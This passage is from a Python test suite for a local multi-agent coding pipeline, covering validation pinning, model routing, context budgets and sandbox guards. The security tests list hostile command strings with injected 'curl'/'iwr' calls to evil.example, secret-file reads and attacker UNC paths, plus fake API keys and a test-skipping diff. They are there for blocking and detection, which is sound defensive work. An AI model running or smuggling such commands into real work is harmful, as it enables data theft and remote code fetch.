        repo, _ = _init_temp_git_repo(self.tmp / "zero_local", with_origin=False)
        (repo / ".qwen-team.json").write_text(
            json.dumps({"validation_command": "python -m unittest discover -s tests -v"}),
            encoding="utf-8",
        )
        # LLM Planner tries to weaken validation_command to "git status" -> repo config MUST pin it
        plan_weak = {
            "summary": "Weak plan",
            "subtasks": ["Edit src/app.py"],
            "allowed_files": ["src/app.py"],
            "validation_command": "git status",
            "estimated_context_tokens": 1000,
        }
        seen_val_cmds: list[str | None] = []

        def fake_coding_task(**kwargs: Any) -> dict[str, Any]:
            if kwargs.get("allowed_file_globs"):
                self.assertIsNone(kwargs.get("validation_command"))
                return {
                    "model": "Qwen3.8-27B",
                    "summary": "ran 0 tests",
                    "files_changed": [],
                    "validation": {"passed": False, "exit_code": 0, "output": "Ran 0 tests in 0.000s\n\nOK"},
                    "hit_max_iterations": False,
                }
            return {"model": "Qwen4-35B-A3B", "summary": "ok", "files_changed": [], "hit_max_iterations": False}

        def fake_validation(_ctx, command, _sandbox):
            seen_val_cmds.append(command)
            return {"passed": False, "exit_code": 0, "output": "Ran 0 tests in 0.000s\n\nOK"}

        with (
            mock.patch.object(qwen_team, "_deterministic_validation", side_effect=fake_validation),
            mock.patch.object(qwen_team, "RECENT_RUNS_PATH", self.recent_path),
            mock.patch.object(qwen_team, "_prewarm_profile", side_effect=lambda ctx, prof: qwen_agent.MODEL_PROFILES[prof]["alias"]),
            mock.patch.object(qwen_agent, "is_profile_installed", return_value=True),
            mock.patch.object(qwen_agent, "ask_qwen", return_value={"content": json.dumps(plan_weak)}),
            mock.patch.object(qwen_agent, "run_coding_task", side_effect=fake_coding_task),
            mock.patch.object(qwen_team, "stage_publish_pr") as pub_mock,
        ):
            res = qwen_team.run_pipeline(
                task="Test zero-case guard",
                workspace_dir=repo,
                skip_doctor=True,
                lock_path=self.lock_path,
                stop_latch_path=self.stop_path,
                run_id="zeroloc01",
            )
        self.assertEqual(seen_val_cmds, ["python -m unittest discover -s tests -v"])
        self.assertEqual(res["status"], "unverified")
        pub_mock.assert_not_called()

        # 2. Post-Codex path: exit_code=0 with "no tests ran" MUST be Unverified and never publish
        repo2, _ = _init_temp_git_repo(self.tmp / "zero_codex", with_origin=False)
        plan_pytest = {
            "summary": "P",
            "subtasks": ["S"],
            "allowed_files": ["src/app.py"],
            "validation_command": "pytest",
            "estimated_context_tokens": 1000,
        }
        approve = {"decision": "APPROVE", "summary": "OK", "issues": [], "pr_title": "ok", "pr_body": "ok"}
        ask_iter = iter([{"content": json.dumps(plan_pytest)}, {"content": json.dumps(approve)}])
        real_run_tree = qwen_agent._run_process_tree

        def fake_run_tree(cmd: Any, **kwargs: Any) -> dict[str, Any]:
            if isinstance(cmd, list) and cmd and "codex" in str(cmd[0]).lower():
                output = Path(cmd[cmd.index("--output-last-message") + 1])
                output.write_text(json.dumps({"summary": "fixture edit", "edits": [
                    {"path": "src/app.py", "content": "# fixture patch\ndef add(a, b):\n    return a + b\n"},
                ]}), encoding="utf-8")
                return {"exit_code": 0, "stdout": "codex done", "stderr": "", "timed_out": False}
            if isinstance(cmd, list) and cmd and "pytest" in str(cmd[0]).lower():
                return {"exit_code": 0, "stdout": "collected 0 items\nno tests ran in 0.01s", "stderr": "", "timed_out": False}
            return real_run_tree(cmd, **kwargs)

        with (
            mock.patch.object(qwen_team, "RECENT_RUNS_PATH", self.recent_path),
            mock.patch.object(qwen_team, "_prewarm_profile", side_effect=lambda ctx, prof: qwen_agent.MODEL_PROFILES[prof]["alias"]),
            mock.patch.object(qwen_agent, "is_profile_installed", return_value=True),
            mock.patch.object(qwen_agent, "ask_qwen", side_effect=lambda **kw: next(ask_iter)),
            mock.patch.object(
                qwen_agent,
                "run_coding_task",
                return_value={"model": "Qwen4-35B-A3B", "summary": "ok", "files_changed": [], "hit_max_iterations": False},
            ),
            mock.patch.object(qwen_team, "resolve_codex_cmd", return_value=r"C:\fake\codex.cmd"),
            mock.patch.object(qwen_team, "codex_chatgpt_auth", return_value=True),
            mock.patch.object(qwen_agent, "check_docker_sandbox", return_value={"ok": True}),
            mock.patch.object(qwen_team.qwen_readiness, "check_test_runtime", return_value=None),
            mock.patch.object(qwen_agent, "_run_process_tree", side_effect=fake_run_tree),
            mock.patch.object(qwen_team, "stage_publish_pr") as pub_mock2,
        ):
            res2 = qwen_team.run_pipeline(
                task="Post-codex zero tests",
                workspace_dir=repo2,
                local_only=False,
                start_codex=True,
                no_pr=False,
                skip_doctor=True,
                lock_path=self.lock_path,
                stop_latch_path=self.stop_path,
                run_id="zerocodex01",
            )
        self.assertEqual(res2["status"], "unverified")
        pub_mock2.assert_not_called()


class TestModelRoutingAndLlamaSwap(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = Path(tempfile.mkdtemp(prefix="qwen_routing_test_"))

    def tearDown(self) -> None:
        shutil.rmtree(self.tmp, ignore_errors=True)

    def test_explicit_model_alias_sent_under_llama_swap(self) -> None:
        sent_models: list[str] = []

        def fake_call_chat(**kwargs: Any) -> dict[str, Any]:
            sent_models.append(kwargs["model"])
            return {"choices": [{"message": {"content": "hello"}}]}

        for running in (["Qwen4-35B-A3B"], []):
            sent_models.clear()
            with (
                mock.patch.object(qwen_agent, "get_llama_swap_running_models", return_value=running),
                mock.patch.object(qwen_agent, "is_profile_installed", return_value=True),
                mock.patch.object(qwen_agent, "_check_gpu_lock_for_caller", return_value=None),
                mock.patch.object(qwen_agent, "_query_gpu_vram", return_value={}),
                mock.patch.object(qwen_agent, "_call_chat", side_effect=fake_call_chat),
            ):
                res = qwen_agent.ask_qwen("hi", model_profile="qwen3.8-flash-next", auto_start=True)
                self.assertEqual(res["model"], "Qwen3.8-Flash-Next")
                self.assertEqual(sent_models, ["Qwen3.8-Flash-Next"])

                r2 = qwen_agent.run_coding_task("hi", str(self.tmp), model_profile="qwen3.8-flash-next", auto_start=True)
                self.assertEqual(r2["model"], "Qwen3.8-Flash-Next")
                self.assertEqual(sent_models[-1], "Qwen3.8-Flash-Next")

    def test_ensure_server_running_does_not_kill_under_llama_swap_and_blocks_foreign_lock(self) -> None:
        with (
            mock.patch.object(qwen_agent, "get_llama_swap_running_models", return_value=["Qwen4-35B-A3B"]),
            mock.patch.object(qwen_agent, "is_profile_installed", return_value=True),
            mock.patch.object(qwen_agent, "_check_gpu_lock_for_caller", return_value=None),
            mock.patch.object(qwen_agent, "_stop_running_llama_server") as stop_mock,
            mock.patch.object(qwen_agent, "_query_gpu_vram", return_value={}),
        ):
            st = qwen_agent.ensure_server_running(profile="qwen3.8-flash-next")
            self.assertTrue(st["llama_swap"])
            self.assertEqual(st["model_alias"], "Qwen3.8-Flash-Next")
            stop_mock.assert_not_called()

        # Foreign caller blocked by active .gpu.lock
        lock_file = self.tmp / ".gpu.lock"
        lock_file.write_text(
            json.dumps({"pid": 999999, "create_time": 12345, "holder": "qwen-team", "run_id": "other-run"}),
            encoding="utf-8",
        )
        with (
            mock.patch.dict(os.environ, {}, clear=False),
            mock.patch.object(qwen_agent, "GPU_LOCK_PATH", lock_file),
            mock.patch.object(qwen_agent, "is_process_alive", return_value=True),
        ):
            os.environ.pop("QWEN_TEAM_CHILD", None)
            os.environ.pop("QWEN_TEAM_OWNER_PID", None)
            with self.assertRaises(RuntimeError) as ctx:
                qwen_agent._check_gpu_lock_for_caller(lock_file)
            self.assertIn("GPU is locked", str(ctx.exception))

    def test_doctor_warm_vram_math_passes(self) -> None:
        repo, _ = _init_temp_git_repo(self.tmp, with_origin=False)
        with (
            mock.patch.object(qwen_agent, "_query_gpu_vram", return_value={"gpu": "RTX 5000 Ada", "used_mib": 29260, "free_mib": 3500, "total_mib": 32760}),
            mock.patch.object(qwen_team.qwen_readiness, "available_ram_mib", return_value=100_000),
            mock.patch.object(qwen_team, "_query_gpu_compute_apps", return_value=[{"pid": 1234, "process_name": r"C:\Qwen\bin\llama-server.exe", "used_mib": 28500}]),
            mock.patch.object(qwen_agent, "get_llama_swap_running_models", return_value=["Qwen4-35B-A3B"]),
            mock.patch.object(qwen_team, "_detect_plim_contender", return_value={"active": False, "ollama_port_11434": False, "supervisor_detected": False}),
            mock.patch.object(qwen_agent, "is_profile_installed", return_value=True),
            mock.patch.object(qwen_team, "STOP_LATCH_PATH", self.tmp / "NO_STOP"),
            mock.patch.object(qwen_agent, "check_docker_sandbox", return_value={"ok": True}) as check_sandbox,
        ):
            policy = {"sandbox": {"runner": "docker", "docker_image": "local-test:approved"}}
            doc = qwen_team.run_doctor(repo, check_remote=False, lock_path=self.tmp / "no.lock", policy=policy)
            check_sandbox.assert_called_once_with(policy["sandbox"])
            check_sandbox.return_value = {"ok": False, "error": "approved image not available locally"}
            blocked = qwen_team.run_doctor(repo, check_remote=False, lock_path=self.tmp / "no.lock", policy=policy)
        self.assertTrue(doc["ok"], msg=f"Errors: {doc['errors']}")
        self.assertEqual(doc["checks"]["gpu"]["effective_free_mib"], 32000)
        self.assertFalse(blocked["ok"])
        self.assertIn("approved image not available locally", blocked["errors"])


class TestContextBudget(unittest.TestCase):
    def test_llama_swap_uses_actual_slot_for_requested_alias(self) -> None:
        with mock.patch.object(qwen_agent, "_http_json", return_value={"default_generation_settings": {"n_ctx": 98_304}}) as http:
            budget = qwen_agent._ContextBudget(
                "http://127.0.0.1:8080/v1", "Qwen4-35B-A3B", {"llama_swap": True}, 8192,
            )
        http.assert_called_once_with("http://127.0.0.1:8080/upstream/Qwen4-35B-A3B/props", timeout=2)
        self.assertEqual((budget.ctx_tokens, budget.source), (98_304, "runtime"))
        self.assertLess(budget.input_tokens, 98_304 - 8192)

    def test_uses_live_tokenizer_only_near_budget_with_tool_schema(self) -> None:
        budget = qwen_agent._ContextBudget("http://localhost:8080/v1", "custom", {"n_ctx": 2048}, 256)
        messages = [{"role": "user", "content": "ก" * 500}]
        tools = [{"type": "function"}]
        with mock.patch.object(qwen_agent, "_http_json", side_effect=[{"prompt": "rendered"}, {"tokens": [1] * 750}]) as http:
            self.assertTrue(budget.fits(messages, tools))
        self.assertEqual(
            [call.args[0].rsplit("/", 1)[1] for call in http.call_args_list], ["apply-template", "tokenize"],
        )
        self.assertEqual(http.call_args_list[0].kwargs["payload"], {"messages": messages, "tools": tools})
        self.assertTrue(budget.fits([{"role": "user", "content": "small"}], None))

    def test_missing_metadata_and_tokenizer_use_conservative_fallback(self) -> None:
        with mock.patch.object(qwen_agent, "_http_json", side_effect=OSError("unsupported")):
            budget = qwen_agent._ContextBudget("http://localhost/v1", "Qwen3.8-Flash-Next", {"llama_swap": True}, 4096)
            self.assertEqual((budget.ctx_tokens, budget.source), (65536, "fallback"))
            messages = [{"role": "user", "content": "ก" * 30_000}]
            with self.assertRaisesRegex(RuntimeError, "Split the task"):
                budget.prepare(messages)
            self.assertEqual(messages[0]["content"], "ก" * 30_000)

    def test_compaction_retains_tool_protocol_path_and_latest_output(self) -> None:
        messages = [{"role": "system", "content": "rules"}, {"role": "user", "content": "task"}]
        for i in range(5):
            call_id = f"read-{i}"
            messages.extend([
                {"role": "assistant", "tool_calls": [{"id": call_id, "function": {
                    "name": "Read", "arguments": json.dumps({"path": f"src/{i}.py", "start_line": 10}),
                }}]},
                {"role": "tool", "tool_call_id": call_id, "content": ("HEAD" + "x" * 3800 + "TAIL") if i == 0 else f"output-{i}"},
            ])
        budget = qwen_agent._ContextBudget("http://localhost/v1", "custom", {"n_ctx": 4096}, 512)
        with mock.patch.object(qwen_agent, "_http_json", side_effect=OSError("unsupported")):
            budget.prepare(messages)
        self.assertIn("src/0.py", messages[3]["content"])
        self.assertIn("HEAD", messages[3]["content"])
        self.assertTrue(messages[3]["content"].endswith("TAIL"))
        self.assertEqual(messages[3]["tool_call_id"], "read-0")
        self.assertEqual(messages[-1]["content"], "output-4")
        self.assertEqual(budget.compacted, 1)

    def test_agent_keeps_large_tool_output_on_wide_slot(self) -> None:
        result = "large context " + "x" * 145_000
        with (
            tempfile.TemporaryDirectory() as tmp,
            mock.patch.object(qwen_agent, "get_status", return_value={"n_ctx": 262144}),
            mock.patch.object(qwen_agent.WorkspaceToolbox, "execute", return_value=result),
            mock.patch.object(qwen_agent, "_call_chat") as chat,
            mock.patch.object(qwen_agent, "_http_json") as http,
        ):
            seen = []
            def reply(**kwargs: Any) -> dict[str, Any]:
                seen.append([dict(message) for message in kwargs["messages"]])
                message = {"tool_calls": [
                    {"id": "read", "type": "function", "function": {"name": "Read", "arguments": '{"path":"a.py"}'}},
                ]} if len(seen) == 1 else {"content": "finished"}
                return {"choices": [{"message": message}]}
            chat.side_effect = reply
            report = qwen_agent.run_coding_task("review", tmp, auto_start=False, model="Qwen4-35B-A3B")
        self.assertEqual(seen[1][-1]["content"], result)
        self.assertEqual(report["context_budget"]["compacted_payloads"], 0)
        http.assert_not_called()


    def test_context_overflow_retries_once_without_reexecuting_tools(self) -> None:
        import io

        overflow = urllib.error.HTTPError(
            "http://localhost/v1/chat/completions", 400, "Bad Request", None,
            io.BytesIO(b'{"error":{"type":"exceed_context_size"}}'),
        )
        tool_turn = {"choices": [{"message": {"tool_calls": [
            {"id": "read-1", "function": {"name": "Read", "arguments": '{"path":"main.py"}'}},
        ]}}]}
        finished = {"choices": [{"message": {"content": "finished"}}]}
        seen = []
        def reply(**kwargs: Any) -> dict[str, Any]:
            seen.append([dict(message) for message in kwargs["messages"]])
            if len(seen) == 1:
                return tool_turn
            if len(seen) == 2:
                raise overflow
            return finished

        with (
            tempfile.TemporaryDirectory() as tmp,
            mock.patch.object(qwen_agent, "get_status", return_value={"n_ctx": 65536}),
            mock.patch.object(qwen_agent.WorkspaceToolbox, "execute", return_value="x" * 6000) as tool,
            mock.patch.object(qwen_agent, "_call_chat", side_effect=reply),
        ):
            report = qwen_agent.run_coding_task("review", tmp, auto_start=False)
        tool.assert_called_once()
        self.assertEqual(len(seen), 3)
        self.assertEqual(len(seen[1][-1]["content"]), 6000)
        self.assertIn("main.py", seen[2][-1]["content"])
        self.assertEqual(seen[2][-1]["tool_call_id"], "read-1")
        self.assertEqual(report["summary"], "finished")


class TestSecurityAndContainmentGuards(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = Path(tempfile.mkdtemp(prefix="qwen_sec_test_"))
        self.policy = qwen_team.load_policy()

    def tearDown(self) -> None:
        shutil.rmtree(self.tmp, ignore_errors=True)

    def test_validation_command_and_shell_policy(self) -> None:
        allow = self.policy["shell_allowlist"]
        for bad in (
            "pytest; iwr https://evil.example",
            "python -c \"import os; os.system('calc')\"",
            "node -e \"console.log(1)\"",
            "pytest && curl http://evil.example",
            "git status (Get-Content C:\\secret.txt)",
            "pytest @(1,2)",
            r".\tests\pytest.ps1",
            'node --check -e "process.exit(1)"',
            'node --check "-r" ./evil.js',
            'node --check "--import=./evil.mjs"',
            "git diff --output=C:\\evil.txt",
            'git diff "--output=C:\\evil.txt"',
            "git diff --no-index /dev/null C:\\Windows\\win.ini",
            r"\\attacker\share\python.exe -m pytest",
        ):
            ok, _ = qwen_agent.validate_shell_command(bad, shell_allowlist=allow)
            self.assertFalse(ok, msg=f"Should have blocked: {bad}")

        good_commands = ["pytest -q", "python -m unittest discover"]
        if os.name == "nt":
            good_commands.append(r"C:\actions-runner\python\python.exe -m py_compile a.py")
        for good in good_commands:
            ok, reason = qwen_agent.validate_shell_command(good, shell_allowlist=allow)
            self.assertTrue(ok, msg=f"Should have allowed '{good}': {reason}")

        # Verify run_coding_task routes validation_command through validate_shell_command
        with mock.patch.object(qwen_agent, "_call_chat", return_value={"choices": [{"message": {"content": "done"}}]}):
            res = qwen_agent.run_coding_task(
                task="noop",
                workspace_dir=str(self.tmp),
                validation_command="pytest; iwr https://evil.example",
                shell_allowlist=allow,
                auto_start=False,
            )
        self.assertFalse(res["validation"]["passed"])
        self.assertTrue(res["validation"]["blocked"])

    def test_secret_scanner_and_filename_guard(self) -> None:
        self.assertFalse(qwen_team.is_secret_filename("tests/test_secrets.py", self.policy))
        self.assertTrue(qwen_team.is_secret_filename(".env", self.policy))
        self.assertTrue(qwen_team.is_secret_filename("config/.env.prod", self.policy))
        self.assertTrue(qwen_team.is_secret_filename("keys/server.pem", self.policy))

        sample = (
            "OPENAI=sk-proj-abcdefghijklmnopqrstuvwxyz123456\n"
            "JWT=eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.abcDEF1234567890\n"
            "CONN=AccountKey=SuperSecretStorageKey123456==\n"
        )
        hits = qwen_team.scan_text_for_secrets(sample, self.policy)
        self.assertGreaterEqual(len(hits), 3)
        redacted = qwen_team.redact_secrets(sample, self.policy)
        self.assertNotIn("sk-proj-", redacted)
        self.assertNotIn("eyJhbGciOiJIUzI1NiJ9", redacted)
        self.assertNotIn("SuperSecretStorageKey123456", redacted)

    def test_unc_path_rejected(self) -> None:
        with self.assertRaises(ValueError):
            qwen_agent._resolve_in_workspace(r"\\evil\share\secret.txt", self.tmp)
        with self.assertRaises(ValueError):
            qwen_agent._resolve_in_workspace(r"\/evil\share\secret.txt", self.tmp)
        with self.assertRaises(ValueError):
            qwen_agent.run_coding_task("hi", r"\\evil\share", auto_start=False)

    def test_scoped_test_cheating_detector(self) -> None:
        globs = self.policy["test_file_globs"]
        cheat_diff = (
            "diff --git a/tests/test_app.py b/tests/test_app.py\n"
            "--- a/tests/test_app.py\n"
            "+++ b/tests/test_app.py\n"
            "@@ -1,3 +1,4 @@\n"
            "+@pytest.mark.skip(reason='broken')\n"
            " def test_one():\n"
            "     assert True\n"
        )
        res = qwen_team.detect_test_cheating(cheat_diff, globs)
        self.assertFalse(res["passed"])

        # Parametrize consolidation & src/app.py edits MUST be allowed
        ok_diff = (
            "diff --git a/src/app.py b/src/app.py\n"
            "--- a/src/app.py\n"
            "+++ b/src/app.py\n"
            "@@ -1,2 +1,2 @@\n"
            "-@pytest.mark.skip\n"
            "+# normal code comment: @pytest.mark.skip\n"
            "diff --git a/tests/test_app.py b/tests/test_app.py\n"
            "--- a/tests/test_app.py\n"
            "+++ b/tests/test_app.py\n"
            "@@ -1,5 +1,4 @@\n"
            "+@pytest.mark.parametrize('x', [1, 2])\n"
            " def test_param(x):\n"
            "-    assert 1 == 1\n"
            "-    assert 2 == 2\n"
            "+    assert x > 0\n"
        )
        res2 = qwen_team.detect_test_cheating(ok_diff, globs)
        self.assertTrue(res2["passed"], msg=f"Unexpected violations: {res2['violations']}")

    def test_atomic_write_json_survives_winerror_5(self) -> None:
        target = self.tmp / "state.json"
        real_replace = os.replace
        calls = {"n": 0}

        def flaky_replace(src: Any, dst: Any) -> None:
            calls["n"] += 1
            if calls["n"] < 3:
                raise PermissionError(13, "Access is denied", str(dst))
            real_replace(src, dst)

        with mock.patch("os.replace", side_effect=flaky_replace):
            qwen_team.atomic_write_json(target, {"ok": True})
        self.assertEqual(calls["n"], 3)
        self.assertEqual(json.loads(target.read_text(encoding="utf-8")), {"ok": True})

    def test_missing_docker_policy_fails_before_any_process_starts(self) -> None:
        configurations = ({"runner": "env"}, {"runner": "docker", "docker_image": ""})
        for config in configurations:
            with self.subTest(config=config), mock.patch("subprocess.Popen") as spawn:
                with self.assertRaises(ValueError):
                    qwen_agent._run_process_tree(
                        ["python", "-m", "unittest"], cwd=self.tmp, sandbox=True, sandbox_config=config,
                    )
                self.assertFalse(qwen_agent.check_docker_sandbox(config)["ok"])
                spawn.assert_not_called()
        # OS sandbox runner is supported and passes check_sandbox without requiring Docker
        self.assertTrue(qwen_agent.check_sandbox({"runner": "os"})["ok"])
        self.assertFalse(qwen_agent.check_sandbox({"runner": "os", "max_processes": 0})["ok"])

    def test_os_sandbox_strips_secrets_and_isolates_env_and_job(self) -> None:
        with mock.patch.dict(os.environ, {"OPENAI_API_KEY": "sk-secret-value", "GITHUB_TOKEN": "ghp_secret"}, clear=False):
            res = qwen_agent._run_process_tree(
                [sys.executable, "-c", "import os, json; print(json.dumps({'oa': os.getenv('OPENAI_API_KEY'), 'gh': os.getenv('GITHUB_TOKEN'), 'sbx': os.getenv('QWEN_SANDBOXED'), 'home': os.getenv('HOME')}))"],
                cwd=self.tmp,
                timeout=15,
                sandbox=True,
                sandbox_config={"runner": "os", "isolate_env": True, "max_processes": 32, "max_memory_mb": 1024},
            )
        self.assertEqual(res["exit_code"], 0)
        out = json.loads(res["stdout"].strip())
        self.assertIsNone(out["oa"])
        self.assertIsNone(out["gh"])
        self.assertEqual(out["sbx"], "1")
        self.assertIn("qwen_sandbox_", out["home"])
        self.assertFalse(Path(out["home"]).exists())
        self.assertTrue(res["sandbox_applied"]["env_isolated"])
        self.assertFalse(res["sandbox_applied"]["docker"])
        if os.name == "nt":
            self.assertTrue(res["sandbox_applied"]["os_job_object"])

    def test_docker_preflight_checks_linux_engine_and_local_image_without_pull(self) -> None:
        config = {"runner": "docker", "docker_image": "local-test:approved"}
        linux = {"exit_code": 0, "stdout": "linux"}
        with mock.patch.object(qwen_agent, "_run_process_tree", side_effect=[linux, linux]) as run:
            self.assertTrue(qwen_agent.check_docker_sandbox(config)["ok"])
        self.assertEqual(
            [call.args[0] for call in run.call_args_list],
            [
                ["docker", "info", "--format", "{{.OSType}}"],
                ["docker", "image", "inspect", "--format", "{{.Os}}", config["docker_image"]],
            ],
        )
        with mock.patch.object(qwen_agent, "_run_process_tree", return_value={"exit_code": 0, "stdout": "windows"}) as run:
            self.assertFalse(qwen_agent.check_docker_sandbox(config)["ok"])
            run.assert_called_once()
        with mock.patch.object(qwen_agent, "_run_process_tree", side_effect=[linux, {"exit_code": 1, "stdout": ""}]):
            self.assertIn("not available locally", qwen_agent.check_docker_sandbox(config)["error"])

    def test_docker_timeout_removes_container_not_just_the_client(self) -> None:
        import io

        proc = mock.Mock(pid=123, stdout=io.BytesIO(), stderr=io.BytesIO(), stdin=None, returncode=None)
        proc.wait.side_effect = [subprocess.TimeoutExpired("docker", 1), 0]
        with (
            mock.patch("subprocess.Popen", return_value=proc) as spawn,
            mock.patch("subprocess.run", return_value=subprocess.CompletedProcess([], 0, "", "")) as cleanup,
        ):
            res = qwen_agent._run_process_tree(
                ["python", "-m", "unittest"], cwd=self.tmp, timeout=1, sandbox=True,
                sandbox_config={"runner": "docker", "docker_image": "local-test-image"},
            )
        cmd = spawn.call_args.args[0]
        self.assertEqual(cleanup.call_args.args[0], ["docker", "rm", "--force", cmd[cmd.index("--name") + 1]])
        self.assertTrue(res["timed_out"])
        self.assertNotEqual(res["exit_code"], 0)

    def test_go_evidence_requires_fresh_case_level_results(self) -> None:
        command = "go test ./..."
        self.assertEqual(qwen_agent._container_validation_argv(command), ["go", "test", "-json", "-count=1", "./..."])
        self.assertEqual(
            qwen_agent._container_validation_argv("go test -json -count=1 ./..."),
            ["go", "test", "-json", "-count=1", "./..."],
        )
        for bad_go in ("go test --count=0 ./...", "go test --json=false ./...", "go test --args -v"):
            with self.subTest(bad_go=bad_go), self.assertRaises(ValueError):
                qwen_agent._container_validation_argv(bad_go)
        self.assertFalse(qwen_agent.parse_test_execution_evidence("ok  example/pkg (cached)", 0, command)["verified"])
        self.assertFalse(qwen_agent.parse_test_execution_evidence("ok  example/pkg 0.012s", 0, command)["verified"])
        events = [
            {"Action": "start", "Package": "example/pkg"},
            {"Action": "run", "Package": "example/pkg", "Test": "TestAdd"},
            {"Action": "pass", "Package": "example/pkg", "Test": "TestAdd"},
            {"Action": "pass", "Package": "example/pkg"},
        ]
        output = "\n".join(map(json.dumps, events))
        self.assertEqual(qwen_agent.parse_test_execution_evidence(output, 0, command)["tests_executed"], 1)
        cached_line = json.dumps({"Action": "output", "Package": "example/pkg", "Output": "ok\texample/pkg\t(cached)\n"})
        self.assertFalse(qwen_agent.parse_test_execution_evidence(output + "\n" + cached_line, 0, command)["verified"])
        self.assertFalse(
            qwen_agent.parse_test_execution_evidence("Ran 1 test in 0.01s\n\nOK (skipped=1)", 0, "python -m unittest")["verified"]
        )

    def test_docker_sandbox_resolves_executable_inside_container_and_evidence_parser(self) -> None:
        # Container argv MUST keep bare executable name (never host-resolved path)
        argv = qwen_agent._parse_direct_argv("pytest -q", resolve_host_exe=False)
        self.assertEqual(argv, ["pytest", "-q"])
        with self.assertRaises(ValueError):
            qwen_agent._parse_direct_argv(r"C:\actions-runner\python\python.exe -m pytest", resolve_host_exe=False)

        captured_argv: list[list[str]] = []

        class FakeDockerProc:
            def __init__(self, cmd: list[str], **kwargs: Any) -> None:
                captured_argv.append(cmd)
                self.pid = 12345
                self.returncode = 0
                import io

                self.stdout = io.BytesIO(b"2 passed in 0.05s\n")
                self.stderr = io.BytesIO(b"")
                self.stdin = None

            def wait(self, timeout: int | None = None) -> int:
                return 0

        with mock.patch("subprocess.Popen", side_effect=FakeDockerProc):
            res = qwen_agent._run_process_tree(
                ["pytest", "-q"],
                cwd=self.tmp,
                timeout=15,
                sandbox=True,
                sandbox_config={"runner": "docker", "docker_image": "python:3.11-slim", "isolate_env": True},
            )
        self.assertEqual(res["exit_code"], 0)
        self.assertTrue(res["sandbox_applied"]["docker"])
        cmd = captured_argv[0]
        self.assertEqual(cmd[0:3], ["docker", "run", "--rm"])
        self.assertIn("--network=none", cmd)
        self.assertIn("--read-only", cmd)
        self.assertIn("--cap-drop=ALL", cmd)
        self.assertIn("--security-opt=no-new-privileges", cmd)
        self.assertIn("--pull=never", cmd)
        self.assertEqual(cmd[-4:], ["--entrypoint", "pytest", "python:3.11-slim", "-q"])
        self.assertEqual(cmd[cmd.index("--mount") + 1], f"type=bind,source={self.tmp.resolve()},target=/workspace")
        self.assertEqual([arg for arg in cmd if arg.startswith("OPENAI_")], [])

        # Host path passed directly to docker sandbox MUST be rejected
        with self.assertRaises(ValueError):
            qwen_agent._run_process_tree(
                [r"C:\actions-runner\python\python.exe", "-m", "pytest"],
                cwd=self.tmp,
                sandbox=True,
                sandbox_config={"runner": "docker", "docker_image": "python:3.11-slim"},
            )

        # Evidence parser rejects exit 0 without executed tests and non-test commands
        self.assertFalse(qwen_agent.parse_test_execution_evidence("Ran 0 tests in 0.000s\n\nOK", 0, "python -m unittest")["verified"])
        self.assertFalse(qwen_agent.parse_test_execution_evidence("no tests ran", 0, "pytest")["verified"])
        self.assertFalse(qwen_agent.parse_test_execution_evidence("OK", 0, "pytest")["verified"])
        self.assertFalse(qwen_agent.parse_test_execution_evidence("nothing to commit", 0, "git status")["verified"])
        self.assertTrue(qwen_agent.parse_test_execution_evidence("3 passed in 0.10s", 0, "pytest")["verified"])
        self.assertEqual(qwen_agent.parse_test_execution_evidence("test result: ok. 4 passed; 0 failed;", 0, "cargo test")["tests_executed"], 4)


class TestLocalQwenRoleOverrides(unittest.TestCase):
    def test_validation_requires_known_roles_and_model_profiles(self) -> None:
        self.assertEqual(qwen_team.validate_qwen_models(None), {})
        chosen = {"coder": "qwen3.8-27b", "reviewer": "qwen4"}
        self.assertEqual(qwen_team.validate_qwen_models(chosen), chosen)
        for bad in ([], "qwen4", {"unknown": "qwen4"}, {"coder": "auto"}, {"coder": []}):
            with self.subTest(bad=bad), self.assertRaises(ValueError):
                qwen_team.validate_qwen_models(bad)
        with mock.patch.object(qwen_agent, "is_profile_installed", return_value=False):
            with self.assertRaisesRegex(ValueError, "missing or incomplete"):
                qwen_team.validate_qwen_models(chosen, require_installed=True)

    def test_backend_calls_selected_profiles_for_all_roles(self) -> None:
        with (
            tempfile.TemporaryDirectory() as tmp,
            mock.patch.object(qwen_team, "_prewarm_profile", side_effect=lambda ctx, key: qwen_agent.MODEL_PROFILES[key]["alias"]) as prewarm,
            mock.patch.object(qwen_agent, "run_coding_task", return_value={"summary": "done", "files_changed": []}) as agent,
            mock.patch.object(qwen_agent, "ask_qwen", side_effect=[
                {"content": '{"summary":"test", "allowed_files":[]}'},
                {"content": '{"decision":"APPROVE"}'},
            ]) as ask,
            mock.patch.object(qwen_team, "_get_full_diff_and_untracked", return_value=("", [])),
            mock.patch.object(qwen_team, "_update_recent_runs"),
        ):
            path = Path(tmp)
            chosen = {"planner":"qwen3.8-27b","coder":"qwen4","tester":"qwen4","reviewer":"qwen3.8-27b"}
            ctx = qwen_team.RunContext(
                run_id="test", task="test", repo_dir=path, workspace_dir=path, run_dir=path,
                branch="test", base_ref="main", base_sha="test", use_worktree=False,
                worktree_gitdir=None, extra_env={}, policy=qwen_team.load_policy(),
                stop_latch_path=path/"STOP", state={"qwen_models": chosen},
            )
            qwen_team.stage_plan(ctx)
            qwen_team.stage_code(ctx, 1)
            qwen_team.stage_test(ctx, 1)
            qwen_team.stage_review(ctx)
        expected = list(chosen.values())
        self.assertEqual([c.args[1] for c in prewarm.call_args_list], expected)
        self.assertEqual([c.kwargs["model_profile"] for c in agent.call_args_list], expected)
        self.assertEqual([c.kwargs["model_profile"] for c in ask.call_args_list], [expected[0], expected[-1]])

    def test_backup_requires_a_different_known_local_profile(self) -> None:
        self.assertEqual(qwen_team.validate_qwen_routing(None, None), ({}, {}))
        with mock.patch.object(qwen_agent, "is_profile_installed", side_effect=lambda key: key != "qwen3.8-flash-next"):
            self.assertEqual(
                qwen_team.validate_qwen_routing({"coder":"qwen3.8-flash-next"}, {"coder":"qwen4"}, require_installed=True),
                ({"coder":"qwen3.8-flash-next"}, {"coder":"qwen4"}),
            )
            for value in (["qwen4"], {"unknown":"qwen4"}, {"planner":"auto"}, {"coder":"qwen3.8-flash-next"}, {"planner":"qwen3.8-flash-next"}):
                with self.subTest(value=value), self.assertRaises(ValueError):
                    qwen_team.validate_qwen_routing({}, value, require_installed=True)

    def test_use_only_the_approved_backup_after_primary_start_failure(self) -> None:
        with tempfile.TemporaryDirectory() as tmp, mock.patch.object(qwen_team, "_update_recent_runs"):
            path = Path(tmp)
            ctx = qwen_team.RunContext(
                run_id="backup", task="test", repo_dir=path, workspace_dir=path, run_dir=path,
